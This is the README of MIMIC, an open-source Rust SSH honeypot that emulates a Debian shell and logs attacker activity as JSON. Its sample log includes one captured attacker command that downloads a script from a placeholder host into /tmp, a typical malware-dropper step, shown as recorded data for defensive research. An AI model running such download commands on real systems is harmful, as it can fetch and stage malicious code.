# MIMIC — SSH Honeypot

[![CI](https://github.com/Kevin1S1/mimic-ssh-honeypot/actions/workflows/ci.yml/badge.svg)](https://github.com/Kevin1S1/mimic-ssh-honeypot/actions/workflows/ci.yml)
[![License: MIT OR Apache-2.0](https://img.shields.io/badge/license-MIT%20OR%20Apache--2.0-blue)](#license)
[![Rust](https://img.shields.io/badge/rust-1.89%2B-orange)](https://www.rust-lang.org/)
[![unsafe: forbidden](https://img.shields.io/badge/unsafe-forbidden-success)](docs/architecture.md#security-invariant)
[![Security Policy](https://img.shields.io/badge/security-policy-blue)](SECURITY.md)

A medium-interaction SSH honeypot written in Rust. It looks like a Debian 12
server: attackers can log in, use a shell with about 100 commands, browse a
filesystem and upload files. Medium-interaction means that the shell answers, but
every answer is emulated in memory. No real shell and no second system is behind
it.

Login attempts, commands, `wget`/`curl` targets and SCP/SFTP uploads are written
as one JSON line per event.

https://github.com/user-attachments/assets/d03d3be6-f769-4540-91d0-ec59b2556179

<sub>Recorded in August 2026. Some details, such as the order of the first log
events, have changed since.</sub>

## Quick start

With Docker. This uses host port 22, and the first start builds the image from
source, which takes a few minutes:

```bash
git clone https://github.com/Kevin1S1/mimic-ssh-honeypot.git
cd mimic-ssh-honeypot
docker compose up -d
ssh root@localhost             # the second password you type is accepted
docker compose logs -f mimic   # the events, as JSON
```

Type any two passwords. The [shipped config](deploy/mimic.toml) rejects the first
password from an address and accepts the second. After that, only the accepted
password works for that account from your address, until the next restart.

Without Docker you need Rust 1.89 or newer and a C compiler. This listens on port
2222 on all interfaces, accepts every password, and stores host keys and uploads
in the current directory:

```bash
cargo run --release
ssh -p 2222 root@localhost     # in a second terminal
```

Excerpt from the log of a session with the shipped login settings (address
replaced, some events and fields left out):

```json
{"timestamp":"2026-12-26T20:36:40.176106Z","level":"INFO","fields":{"event":"auth_attempt","src_ip":"203.0.113.7","username":"root","password":"123456","accepted":false}}
{"timestamp":"2026-12-26T20:36:42.319744Z","level":"WARN","fields":{"event":"auth_attempt","src_ip":"203.0.113.7","username":"root","password":"toor","accepted":true}}
{"timestamp":"2026-12-26T20:36:43.002415Z","level":"INFO","fields":{"event":"command","src_ip":"203.0.113.7","command":"cd /tmp && wget http://198.51.100.7/x.sh","source":"interactive","status":0}}
{"timestamp":"2026-12-26T20:36:43.002456Z","level":"INFO","fields":{"event":"download","src_ip":"203.0.113.7","tool":"wget","url":"http://198.51.100.7/x.sh","dest":"/tmp/x.sh"}}
```

> [!WARNING]
> Before you expose this to the internet, read the [disclaimer](#disclaimer) and
> run it on an isolated host. The Compose stack also starts a daily-reset
> container that has access to the Docker socket, which equals root on the host;
> [Deployment](docs/deployment.md#daily-reset) explains why and how to avoid it.
> If a real SSH server already uses port 22, move it to another port first, or
> you lose remote access to the machine.

## What is interesting about it

- **Attacker input never reaches the operating system through the emulation.**
  The shell, the filesystem and the commands use no process, file or socket API.
  A [test](tests/escape_vectors.rs) scans their source for such APIs and fails CI
  if one appears. `wget` and `nc` record the target and open no connection.
- **No `unsafe` in this crate.** `#![forbid(unsafe_code)]` makes the compiler
  reject it. Dependencies are not covered by that.
- **Limits against abuse.** Connections, session length, run time per line,
  output, virtual files, uploads and log volume all have a limit.
  [One table](SECURITY.md#every-attacker-driven-bound-in-one-place) lists each
  value and the file that enforces it.
- **Close to Debian's OpenSSH 9.2.** Version string, algorithm order, host key
  types, login behaviour and error messages follow the original. Hardware and
  uptime differ from sensor to sensor.
- **Uploads are captured, even interrupted ones.** They are stored under their
  SHA-256 hash, and the log is ready for `jq`, Splunk and Elastic. The
  daily reset deletes stored uploads but keeps the log files, so copy uploads
  elsewhere if you need them longer.

It can still be recognised. For example, the shell has no `for` or `if`, and the
key exchange lacks a few algorithms that OpenSSH offers.
[Where the emulation stops](docs/emulation.md#where-the-emulation-deliberately-stops)
lists the main gaps.

## Compared with Cowrie

[Cowrie](https://github.com/cowrie/cowrie) is older, covers more ground and
is the better choice for many deployments. As of December 2026:

| | MIMIC | Cowrie |
|---|---|---|
| Protocols | SSH | SSH and Telnet |
| What the attacker gets | Emulated shell | Emulated shell, a proxy to real machines or VMs, or an experimental LLM backend |
| `wget` / `curl` | Records the URL and fetches nothing | Fetches the file and keeps it for analysis |
| `for`, `while`, `if`, `case` | Not supported | Supported |
| Session replay | No, events only | Yes, with `playlog` |
| Log output | JSON on stdout and in files | JSON, plus output plugins for Splunk, Elasticsearch, MISP, VirusTotal and others |
| Written in | Rust, one binary | Python 3.11+ |

Choose Cowrie if you want malware samples from download links, Telnet, replay or
a real system behind the honeypot. MIMIC suits you if the sensor must never open
outbound connections for an attacker, or if you prefer a single binary whose
limits are listed in one place.

## How it works

```
 1. Network layer         src/network/       TCP listener, connection limits
 2. SSH engine            src/network/ssh/   key exchange, login, PTY/exec/SCP/SFTP
 ───────────── attacker input is handled in memory from here on ─────────────
 3. Shell emulator        src/shell/         line editing, pipes, variables, quoting
 4. Virtual filesystem    src/vfs/           in-memory tree, symlinks, /proc
 5. Commands              src/commands/      about 100 commands
```

Layers 3 to 5 do no real I/O. The network layer binds the port and stores host
keys and uploads. Outside these layers, `src/config.rs` reads the config file and
`src/logging/` writes the log. See [Architecture](docs/architecture.md).

## Documentation

| Document | Contents |
|---|---|
| [Architecture](docs/architecture.md) | Layers, module boundary, connection limits, project structure |
| [Emulated Environment](docs/emulation.md) | Filesystem snapshot, full command list, session behaviour, where the emulation deliberately stops |
| [Configuration](docs/configuration.md) | Full `mimic.toml` reference and authentication modes |
| [Logging & SIEM](docs/logging.md) | Event catalogue, `jq` triage recipes, Splunk and Elastic/ECS ingestion |
| [Deployment](docs/deployment.md) | Docker, source builds, systemd, daily reset |
| [SECURITY.md](SECURITY.md) | Threat model, attack-surface matrix, vulnerability reporting |
| [CONTRIBUTING.md](CONTRIBUTING.md) | Module-boundary rule, `// ponytail:` markers, local checks |
| [CHANGELOG.md](CHANGELOG.md) | Release history |

## Contributing

Pull requests are welcome. Before submitting, run the same checks CI does:

```bash
cargo fmt --all -- --check
cargo test --workspace --all-targets
cargo clippy --workspace --all-targets --all-features -- -D warnings
```

See [CONTRIBUTING.md](CONTRIBUTING.md) for the two conventions that are
specific to this repo: the module boundary that a test enforces, and the
`// ponytail:` marker for deliberate shortcuts.

## Disclaimer

> This software is provided **"as is"**, without warranty of any kind, express or
> implied. The authors and contributors are not responsible for any damage, data
> loss, security incidents, or legal consequences resulting from the use, misuse,
> or inability to use this software.

MIMIC is a security research tool. Deploying it carries legal and operational
responsibilities that rest entirely with the operator:

1. **Legal compliance** — ensure your deployment complies with all applicable
   local, national, and international laws, including data protection
   legislation (e.g. GDPR), wiretapping/monitoring statutes, and computer crime
   laws.
2. **Data handling** — honeypots collect third-party data (IP addresses,
   credentials, uploaded files). You are responsible for lawful handling,
   appropriate retention policies, and any breach notification obligations.
3. **Network isolation** — deploy in a dedicated, isolated environment.
   Misconfiguration can expose adjacent infrastructure. The authors assume no
   liability if the honeypot is used as a pivot point.
4. **Prohibited uses** — this tool must not be used for unauthorised
   surveillance, entrapment, or any form of offensive cyber operations.
5. **No security guarantees** — MIMIC is designed with defence-in-depth
   principles, but no software is immune to unknown vulnerabilities. Layer
   additional controls (firewalls, VLANs, monitoring) around any production
   deployment.

## License

Licensed under either of [MIT](LICENSE-MIT) or [Apache-2.0](LICENSE-APACHE) at
your option.
